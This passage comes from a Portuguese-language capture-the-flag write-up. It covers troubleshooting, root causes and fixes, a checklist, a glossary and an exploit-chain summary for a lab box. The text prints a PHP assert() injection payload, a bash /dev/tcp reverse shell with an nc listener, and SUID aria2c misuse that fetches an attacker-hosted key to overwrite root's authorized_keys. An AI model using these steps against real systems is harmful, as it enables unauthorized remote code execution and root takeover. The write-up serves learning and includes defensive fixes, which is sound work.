
## Troubleshooting

### 1. `curl` do payload de reverse shell "trava"/estoura timeout

**Observado:** ao disparar a URL do reverse shell com `--max-time 5`, o `curl` retorna `exit code 28` (timeout) e nenhuma resposta HTTP chega.
**Por quê:** `system()` só retorna quando o processo filho termina — e o processo filho aqui é um `bash -i` interativo que só termina quando a sessão é encerrada. O servidor Apache fica com aquele worker travado esperando `system()` retornar, então nunca fecha a resposta HTTP.
**Não é uma falha:** é o comportamento esperado de qualquer reverse shell disparado via `system()`/`exec()` sobre HTTP. A confirmação de sucesso vem do listener (`nc`), não da resposta do `curl`.

### 2. `nc` iniciado direto no terminal não aceita comandos programáticos

**Observado:** depois de conectar o shell reverso, tentar `echo "comando" | algum-pipe` para o processo `nc` de fundo não tinha efeito — o `stdin` do `nc` continuava sendo o terminal original.
**Causa:** `nc -lnvp PORTA &` herda `stdin` do processo pai (a sessão de shell que o iniciou), não um arquivo controlável externamente.
**Correção:** matar o `nc` antigo e recriar com uma FIFO no meio (`cat fifo | nc -lnvp PORTA`), mais um segundo processo (`tail -f /dev/null > fifo`) para manter a FIFO aberta entre comandos — ver Fase 4.

### 3. Servidor HTTP auxiliar devolvendo 404 para a chave pública

**Observado:** a primeira tentativa de `aria2c` baixando `http://192.168.45.170:8000/id_rsa_root.pub` retornou `Resource not found` (404), embora o arquivo existisse no diretório esperado.
**Causa:** já havia um processo `python3 -m http.server 8000 --bind 192.168.45.170` de uma sessão anterior ocupando a porta 8000, servindo o diretório `/tmp` (não o diretório com a chave pública nova). O novo processo `http.server` sequer conseguiu abrir a porta (`OSError: [Errno 98] Address already in use`), mas o processo antigo continuou respondendo silenciosamente no lugar dele.
**Correção:** verificar com `ss -tlnp | grep 8000` e `readlink -f /proc/PID/cwd` qual diretório o processo já em execução realmente serve, e copiar o arquivo da chave pública para lá (`/tmp/id_rsa_root.pub`) em vez de assumir que o novo comando teria efeito.

### 4. `aria2c -o /caminho/absoluto` não escreve no caminho esperado

**Observado:** a primeira tentativa de sobrescrita usou `-o /root/.ssh/authorized_keys` (caminho absoluto direto na flag `-o`) e retornou erro, com o log mostrando o caminho final resolvido como `/var/www/html//root/.ssh/authorized_keys` — ou seja, concatenado com o diretório de trabalho atual do processo (`/var/www/html`, de onde o PHP disparou o `system()`), não um caminho absoluto de verdade.
**Causa:** no `aria2c`, a flag `-o`/`--out` é sempre **relativa** ao diretório definido por `--dir` (que, se omitido, é o diretório de trabalho atual do processo) — mesmo que o valor passado comece com `/`, o comportamento observado tratou-o como parte do nome do arquivo dentro desse diretório-base, não como caminho absoluto independente.
**Correção:** separar as duas responsabilidades — `--dir=/root/.ssh` (diretório-base absoluto real) e `-o authorized_keys` (nome do arquivo, relativo a esse diretório) — como usado na versão final da Fase 7.

---

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Code injection via `assert()` | Passar uma **string** interpolada com dado do usuário para `assert()`, que nas versões antigas do PHP (< 8) avalia strings como código PHP real | Nunca usar `assert()` para validação de entrada — usar comparação direta (`if (strpos($file, '..') !== false) { die(...); }`), sem `assert()` no meio. Migrar para PHP 8+, onde o suporte a `assert()` com string foi removido, elimina a classe inteira do bug |
| SUID em `/usr/bin/aria2c` | Bit SUID setado num binário de propósito geral (cliente de download) sem necessidade real de privilégio elevado | Remover o bit SUID (`chmod u-s /usr/bin/aria2c`) — `aria2c` não precisa rodar como root para nenhum uso legítimo de download de usuário comum |

---

## Checklist de replicação

- [ ] `ip addr show tun0` confirma IP da VPN antes de iniciar
- [ ] Nmap etapa 1 (todas as portas) → etapa 2 (versão, com números reais de porta)
- [ ] `curl -sI` + `whatweb` antes de qualquer scanner de diretório
- [ ] Ver código-fonte da página e identificar padrões `?param=valor` que soem a inclusão de arquivo
- [ ] Testar aspas simples no parâmetro suspeito — comparar código HTTP e tamanho da resposta
- [ ] Se `500`/corpo vazio: suspeitar de `assert()`/`eval()` — testar `system('id')` percent-encoded
- [ ] Reverse shell com FIFO (não só `nc` direto) para permitir automação de comandos
- [ ] Buscar flag (`local.txt`/`proof.txt`) imediatamente após `id/whoami/hostname`
- [ ] `sudo -l` antes de qualquer outra enumeração de privesc
- [ ] `find / -perm -4000 -type f` e conferir cada binário incomum no GTFOBins
- [ ] Conferir a sintaxe exata do GTFOBins (`--dir` vs `-o` com caminho absoluto) antes de assumir que o comando "óbvio" funciona
- [ ] Ler o conteúdo de toda flag encontrada — nunca confiar só no nome do arquivo

---

## Glossário

| Termo | Definição |
|---|---|
| **SUID** | Bit de permissão que faz um executável rodar com o UID do dono do arquivo, não de quem o executa |
| **RCE** | *Remote Code Execution* — execução de código/comando arbitrário a partir de uma interação remota (aqui, uma requisição HTTP) |
| **CWE-95** | *Common Weakness Enumeration* 95 — categoria "Eval Injection", injeção de código através de funções que avaliam string como código (`eval`, `assert` com string) |
| **`assert()`** | Função do PHP para checagem de condições em depuração; até o PHP 7.x, aceitava argumento string e o avaliava como código PHP real (removido no PHP 8) |
| **FIFO / named pipe** | Arquivo especial que atua como fila: dados escritos por um processo podem ser lidos por outro, usado aqui para enviar comandos a um shell reverso em segundo plano |
| **GTFOBins** | Catálogo de binários Unix legítimos que podem ser abusados para escalar privilégio quando têm SUID, permissão `sudo`, ou são invocados por processo privilegiado |
| **`authorized_keys`** | Arquivo do OpenSSH que lista chaves públicas autorizadas a autenticar como o usuário dono do arquivo, sem senha |
| **Reverse shell** | Shell interativa iniciada pelo alvo em direção ao atacante, contornando bloqueios de conexão de entrada |
| **Arquivo-isca** | Arquivo com nome de flag esperado (`root.txt`) mas conteúdo intencionalmente enganoso, apontando para o arquivo real |
| **PTY** | *Pseudo-terminal* — terminal virtual necessário para programas que exigem TTY interativo (como `sudo` pedindo senha) |

---

## Cadeia de exploração resumida

```
nmap (22, 80) → curl -sI + whatweb → padrão ?page=X no HTML
→ teste aspas simples → 500/corpo vazio → hipótese assert() injection
→ payload ' and system('id') or ' (percent-encoded) → RCE confirmado (www-data)
→ reverse shell (bash -i >& /dev/tcp) + FIFO para interação
→ find flag (local.txt) IMEDIATO → sudo -l (sem tty) → find SUID
→ /usr/bin/aria2c com SUID → GTFOBins: download escreve qualquer arquivo como root
→ ssh-keygen + http.server → aria2c --dir=/root/.ssh -o authorized_keys → sobrescrita
→ ssh -i id_rsa_root root@alvo → root@assertion → proof.txt
```
